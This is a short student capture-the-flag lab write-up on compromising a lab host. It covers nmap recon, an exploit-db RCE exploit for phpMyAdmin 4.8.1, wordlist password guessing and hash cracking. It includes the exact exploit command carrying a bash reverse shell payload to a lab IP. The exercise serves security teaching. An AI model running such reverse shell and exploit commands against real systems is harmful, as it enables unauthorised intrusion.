# Exploiting Nancurinir

***

 - used **nslookup -vc nancurunir.shire.org 10.0.5.22** to find the target IP of 10.0.5.28
 - used **nmap -sV -O -A 10.0.5.31** to show that port 80 was open

***

 - I used **dirb** to see the apache server is using phpmyadmin. I used curl to find the version (4.8.1)
 - i also used **searchsploit phpmyadmin 4.8.1** and **searchsploit -m /php/webapps/50457.py** to find apache server and RCE exploit

***

 - Using cewl I made a custom wordlist and found the password "shallnotpass" worked for user gandalf
 - Found root user hashed password by looking through database... 
 - i used a hash cracking website and found the password was gandalfthewhite
 - Using the RCE exploit I created a simple bash reverse tcp connection back to my machine using **nc -nvlp 4444** and  **python3 50457.py 10.0.5.28 80 /phpmyadmin gandalf shallnotpass "bash -c 'bash -i >& /dev/tcp/10.0.17.86/4486 0>&1'"**
 - I was able to switch user to gandalf who was a sudoer and got the user and root flags all in one screenshot 

***

## Reflection

 - I used this website a lot: https://www.exploit-db.com/searchsploit
 - I struggled finding an exploit for a while so I consulted online and a couple classmates who were able to guide me in the right direction.